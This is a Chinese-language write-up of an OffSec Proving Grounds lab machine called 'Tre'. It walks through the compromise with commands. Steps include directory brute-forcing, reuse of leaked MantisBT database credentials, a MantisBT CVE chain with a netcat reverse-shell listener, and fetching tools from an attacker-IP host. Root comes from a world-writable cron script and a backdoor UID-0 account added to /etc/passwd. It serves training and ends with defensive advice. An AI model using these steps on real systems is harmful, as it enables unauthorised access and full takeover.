# Tre 靶機滲透測試紀錄

> [!info] **靶機基本資訊**
> - **平台**：OffSec Proving Grounds (Play)
> - **作業系統**：Linux (Debian)
> - **難易度**：Intermediate
> - **目標**：取得 `/home/tre/local.txt` 與 `/root/proof.txt`

---

## 🔍 1. 偵察與列舉 (Reconnaissance & Enumeration)

### 🚀 連接埠掃描 (Nmap)
使用 Nmap 掃描全連接埠與服務版本：
```bash
sudo nmap -v -sS -oA syn_full <Target-IP>
sudo nmap -v -sC -sV -oA nse <Target-IP>
```

**掃描結果整理：**

| 連接埠 (Port) | 服務 (Service) | 版本 (Version) | 備註 / 潛在漏洞點 |
| ---------- | ------------ | ------------ | ---------- |
| 22/tcp     | SSH          | OpenSSH 7.9p1 Debian 10+deb10u2 | 支援密碼登入 |
| 80/tcp     | HTTP         | Apache httpd 2.4.38 (Debian) | 首頁僅顯示圖片 `/file.jpg` |
| 8082/tcp   | HTTP         | nginx 1.14.2 | 首頁同樣僅顯示圖片 `/file.jpg` |

---

### 🌐 網頁服務列舉 (Web Enumeration)
訪問 `http://<Target-IP>/` 與 `http://<Target-IP>:8082/` 皆只回傳一張圖片，需進行目錄與檔案爆破。

#### 📁 目錄爆破 (Feroxbuster / ffuf)
使用 `feroxbuster` 搭配 `big.txt` 掃描：
```bash
feroxbuster -u http://<Target-IP>/ -w /usr/share/wordlists/dirb/big.txt -k --quiet -s 200
```
再針對 `.php` 副檔名掃描：
```bash
feroxbuster -u http://<Target-IP>/ -w /usr/share/wordlists/dirb/big.txt -k --quiet -s 200 -x .php
```
亦可使用 `ffuf` 搭配多組字典掃描：
```bash
wordlists=("quickhits.txt" "common.txt" "dirsearch.txt" "raft-large-files-lowercase.txt" "raft-large-directories-lowercase.txt" "raft-large-words.txt" "directory-list-2.3-big.txt")
for w in $wordlists; do ffuf -u http://<Target-IP> -w $w -v -c -s -t 50 -fs 0; done
```

**發現的敏感路徑：**
- `http://<Target-IP>/mantisbt/config/a.txt` - *MantisBT 設定檔洩漏，內含資料庫帳密與加密 Salt*
- `http://<Target-IP>/adminer.php` - *Adminer 4.4.7 資料庫登入介面*
- `http://<Target-IP>/cms/vendor/bin/jp.php` - *BigTree CMS 路徑（經測試為兔子洞）*
- `http://<Target-IP>/system/` - *內含 `cron/cron.txt`、`error.txt`、`log/`*

檢視 `/mantisbt/config/a.txt` 內容，取得資料庫設定資訊：
```php
# --- Database Configuration ---
$g_hostname      = 'localhost';
$g_db_username   = 'mantissuser';
$g_db_password   = 'password@123AS';
$g_database_name = 'mantis';
$g_db_type       = 'mysqli';
# --- Security ---
$g_crypto_master_salt = 'dsf34H@sds$242347832842309843294829304djfkdjsfkd';
```

---

## ⚡ 2. 漏洞分析與初始存取 (Vulnerability Analysis & Initial Access)

### 🕵️ 漏洞分析 (Vulnerability Assessment)
- **路徑 A（資料庫憑證洩漏 + 密碼複用）**：透過 `/adminer.php` 使用 `a.txt` 洩漏的資料庫帳密登入，從 `mantis_user_table` 取得系統使用者 `tre` 的密碼並嘗試 SSH 登入。
- **路徑 B（MantisBT 2.3.0 RCE）**：`/mantisbt/admin/` 顯示版本為 MantisBT `2.3.0`，存在未授權密碼重設（CVE-2017-7615）與命令注入（CVE-2019-15715）漏洞，可串聯取得 `www-data` 反彈 Shell。

---

### 🔑 初始存取突破 (Exploitation)

#### 方法 A：Adminer 登入資料庫 -> SSH 登入 `tre`
1. 訪問 `http://<Target-IP>/adminer.php`，使用以下憑證登入：
   > [!key] **Database Credentials**
   > *   **System**: `MySQL`
   > *   **Server**: `localhost`
   > *   **Username**: `mantissuser`
   > *   **Password**: `password@123AS`
   > *   **Database**: `mantis`
2. 查詢 `mantis_user_table` 資料表，發現 `tre` 帳號紀錄：
   - `username`: `tre`
   - `realname`: `Tr3@123456A!`
   - `password`: `64c4685f8da5c2225de7890c1bad0d7f`
   - `cookie_string`: `bp9uP3SY4tyKMFHSytb2RyecV5fPrsvGjb4sLboLkoyodEPn0NbZID9GhRURGAvf`
3. 嘗試以 `Tr3@123456A!` 透過 SSH 登入 `tre` 帳號：
   ```bash
   ssh tre@<Target-IP>
   ```
   成功登入並讀取 `/home/tre/local.txt`。

#### 方法 B（替代路徑）：MantisBT Pre-Auth Password Reset + Command Injection RCE
1. 先利用資料庫取得的 `administrator` Cookie（`MANTIS_STRING_COOKIE=OHysKA8CiRbsM1LW0ZoWIF0gP6EGOwJovGZvGgJfDHkrPmaf2Y7qOVecYBxXDCri`）確認 `/mantisbt/admin/` 版本為 `2.3.0`。
2. 串聯 CVE-2017-7615（透過 `/mantisbt/account_update.php` 重設 `verify_user_id=1` 的密碼）與 CVE-2019-15715（命令注入）Exploit 取得 `www-data` 反彈 Shell：
   ```bash
   nc -lvnp 4444
   ```
3. 取得 `www-data` Shell 後讀取 `/home/tre/local.txt`，再使用上述資料庫密碼 `Tr3@123456A!` 透過 SSH 登入 `tre`。

---

## 📈 3. 特權提升 (Privilege Escalation)

### 🕵️ 本地資訊收集 (Local Enumeration)
1. 檢查 `sudo -l` 權限：
   ```bash
   tre@tre:~$ sudo -l
   User tre may run the following commands on tre:
       (ALL) NOPASSWD: /sbin/shutdown
   ```
2. 傳送並執行 `linpeas.sh` 或 `pspy64` 進行背景程序與權限列舉：
   ```bash
   # 攻擊機啟動 HTTP 伺服器
   python3 -m http.server 80

   # 目標機下載並執行
   wget http://<Attacker-IP>/linpeas.sh
   wget http://<Attacker-IP>/pspy64
   chmod +x pspy64 && ./pspy64
   ```
3. `pspy64` 監控顯示 `root`（`UID=0`）每秒／於開機啟動後執行 `/bin/bash /usr/bin/check-system`：
   ```text
   <DATE> CMD: UID=0    PID=5527   | /bin/bash /usr/bin/check-system
   ```
   檢查該腳本權限，發現對所有使用者皆可寫（`-rw----rw-`）：
   ```bash
   tre@tre:~$ ls -l /usr/bin/check-system
   -rw----rw- 1 root root 135 May 12  2020 /usr/bin/check-system
   ```

---

### 👑 提權利用 (Exploitation to Root)

#### 方法 A：賦予 `find` SUID 權限並以 GTFOBins 逃逸
1. 將 `chmod +s /usr/bin/find` 寫入 `/usr/bin/check-system`：
   ```bash
   echo 'chmod +s /usr/bin/find' > /usr/bin/check-system
   ```
2. 使用 `sudo` 權限重啟系統以確保腳本於開機流程觸發（或等待背景循環執行）：
   ```bash
   sudo /sbin/shutdown -r now
   ```
3. 重新 SSH 登入 `tre` 後，確認 `/usr/bin/find` 已具備 SUID 權限，利用 GTFOBins 取得 `root` Shell：
   ```bash
   find . -exec /bin/sh -p \; -quit
   ```
4. 讀取 `/root/proof.txt`。

#### 方法 B（替代路徑）：賦予 `nano` SUID 權限並新增 UID 0 帳號
1. 將 `chmod +s /usr/bin/nano` 寫入 `/usr/bin/check-system` 並執行 `sudo /sbin/shutdown -r` 重啟。
2. 確認 `/bin/nano` 權限為 `-rwsr-sr-x` 後，使用 `mkpasswd` 生成 SHA-512 密碼雜湊：
   ```bash
   mkpasswd -m sha-512 p4ssw0rd SomeRandomSalt
   ```
3. 使用 `nano /etc/passwd` 與 `nano /etc/shadow` 新增 UID `0` 的 `root2` 帳號：
   ```text
   root2:x:0:0:root:/root:/bin/bash
   ```
4. 切換至 `root2` 並讀取 Flag：
   ```bash
   su root2
   cat /root/proof.txt
   ```

---

## 💡 4. 心得與學習點 (Key Takeaways)

1. **為什麼這個漏洞會存在？**
   - 網頁目錄下殘留未受存取控制的設定備份檔（`/mantisbt/config/a.txt`），直接暴露資料庫帳號密碼。
   - 系統使用者 `tre` 與 MantisBT 資料庫 `realname` 欄位使用了相同的密碼，造成憑證複用。
   - `/usr/bin/check-system` 由 `root` 執行卻設定為全域可寫（`606`），搭配 `sudo /sbin/shutdown` 重啟即可穩定觸發提權。
2. **安全防禦建議：**
   - 移除或嚴格限制設定檔備份與資料庫管理介面（`adminer.php`）的對外存取。
   - 避免不同服務與系統帳號共用密碼，並及時更新 MantisBT 至修補版本。
   - 定期稽核由 `root` 執行的系統腳本權限，移除不必要的 `other` 寫入權限。
3. **我學到了什麼新技巧？**
   - `sudo /sbin/shutdown` 本身雖無法直接開 Shell，但能作為觸發「開機啟動之可寫系統腳本」的關鍵拼圖。
